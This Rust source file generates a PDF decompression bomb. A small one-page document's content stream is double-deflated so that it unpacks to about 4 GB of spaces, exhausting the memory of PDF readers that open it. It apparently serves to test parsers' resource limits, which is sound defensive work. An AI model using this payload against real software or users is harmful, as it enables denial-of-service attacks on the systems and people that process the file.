//! A small document that unpacks to far more than fits into memory.

use std::io::{self, Write};

use flate2::Compression;
use flate2::write::{DeflateEncoder, ZlibEncoder};
use pdf_writer::{Finish, Name, Pdf, Rect, Ref};

/// How much one packed piece unpacks to, in bytes.
const PIECE: usize = 1024 * 1024;
/// How many pieces the content of the page has. Together they unpack to 4 GB.
const PIECES: usize = 4096;

/// Returns the bytes of a document whose page unpacks to 4 GB of spaces.
///
/// # Errors
///
/// Fails when packing fails.
pub fn bomb() -> io::Result<Vec<u8>> {
    let content = pack_twice()?;
    let (catalog, tree, page, stream) = (Ref::new(1), Ref::new(2), Ref::new(3), Ref::new(4));
    let mut pdf = Pdf::new();
    pdf.catalog(catalog).pages(tree);
    pdf.pages(tree).kids([page]).count(1);
    pdf.page(page)
        .parent(tree)
        .media_box(Rect::new(0.0, 0.0, 595.0, 842.0))
        .contents(stream);
    let mut writer = pdf.stream(stream, &content);
    writer
        .insert(Name(b"Filter"))
        .array()
        .items([Name(b"FlateDecode"), Name(b"FlateDecode")]);
    writer.finish();
    Ok(pdf.finish())
}

/// Packs the spaces, and packs the result again.
fn pack_twice() -> io::Result<Vec<u8>> {
    // After a flush nothing refers back to earlier data, so the same piece can be repeated
    let mut piece = DeflateEncoder::new(Vec::new(), Compression::best());
    piece.write_all(&vec![b' '; PIECE])?;
    piece.flush()?;
    let mut outer = ZlibEncoder::new(Vec::new(), Compression::best());
    // The two bytes that start packed data of this kind
    outer.write_all(&[0x78, 0xDA])?;
    for _ in 0..PIECES {
        outer.write_all(piece.get_ref())?;
    }
    outer.finish()
}
